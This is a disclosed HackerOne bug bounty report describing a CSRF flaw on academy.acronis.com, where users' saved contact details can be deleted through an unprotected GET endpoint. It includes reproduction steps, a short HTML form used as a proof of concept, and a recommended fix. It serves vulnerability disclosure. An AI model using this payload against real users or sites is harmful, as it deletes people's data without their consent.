---
title: "Delete any user's added Email,Telephone,Fax,Address,Skype via csrf in (https://academy.acronis.com/)"
type: raw-vuln-report
source: hackerone
program: acronis
platform_id: "709537"
url: https://hackerone.com/reports/709537
severity: low
state: closed
published: 2023-04-25
submitted: 2019-10-08
fetched_at: 2026-11-04
immutable: true
---

# Delete any user's added Email,Telephone,Fax,Address,Skype via csrf in (https://academy.acronis.com/)

## Report Details
- **Report ID**: 709537
- **URL**: https://hackerone.com/reports/709537
- **State**: Closed
- **Severity**: low
- **Submitted**: 2019-10-08T07:14:42.829Z
- **Disclosed**: 2023-04-25T09:08:21.029Z

## Reporter
- **Username**: imranhudaa
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: acronis

## Vulnerability Information
Hi there,

It is possible to delete anyone's added email,telephone,fax,address,Skype via CSRF in `GET`  method. The action is performed via `GET`method without any CSRF protection.

# Steps to reproduce

-   login to your https://academy.acronis.com account
-   navigate to `https://academy.acronis.com/#/account/edit/account_id/<your_id>`
-   add any email,telphone,fax,addres,skype 
-   try deleting them and capture the request 
-   you'll see the request is performed in `GET` method without any CSRF protection

#POC

```
<html>
  <body>
    <form action="https://academy.acronis.com/account/delete-contact/contact_id/<your_id>">
      <input type="submit" value="Submit request" />
    </form>
  </body>
</html>
```

#Fix 
 Use X-CSRF token or perform the action in `POST` method with a CSRF token.

## Impact

Delete any user's added  email,telephone,fax,address,Skype with CSRF attack.

## Attachments
No attachments
